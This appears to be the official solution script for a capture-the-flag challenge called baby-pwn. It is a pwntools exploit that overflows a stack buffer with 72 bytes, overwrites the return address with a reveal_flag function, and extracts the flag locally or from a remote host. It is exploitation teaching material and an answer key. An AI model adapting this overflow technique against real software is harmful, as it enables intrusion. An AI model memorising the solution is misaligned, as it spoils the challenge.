#!/usr/bin/env python3
"""Official solution for baby-pwn (ret2win)."""

import argparse
import re
from pathlib import Path

from pwn import ELF, context, p64, process, remote

HERE = Path(__file__).resolve().parent
BINARY = HERE.parent / "files" / "baby-pwn"
FLAG_RE = re.compile(rb"SSL_CTF\{[a-z0-9]+\}")
RET_OFFSET = 72


def build_payload(binary: Path = BINARY) -> bytes:
    elf = ELF(str(binary), checksec=False)
    context.binary = elf
    return b"A" * RET_OFFSET + p64(elf.symbols["reveal_flag"])


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--host")
    parser.add_argument("--port", type=int, default=9101)
    parser.add_argument("--binary", type=Path, default=BINARY)
    args = parser.parse_args()

    context.log_level = "error"
    payload = build_payload(args.binary)

    if args.host:
        io = remote(args.host, args.port)
    else:
        io = process(str(args.binary), cwd=str(args.binary.parent.parent / "app"))

    io.sendline(payload)
    output = io.recvall(timeout=5)
    io.close()

    match = FLAG_RE.search(output)
    if not match:
        raise SystemExit(f"flag not found in output:\n{output!r}")
    print(match.group().decode())


if __name__ == "__main__":
    main()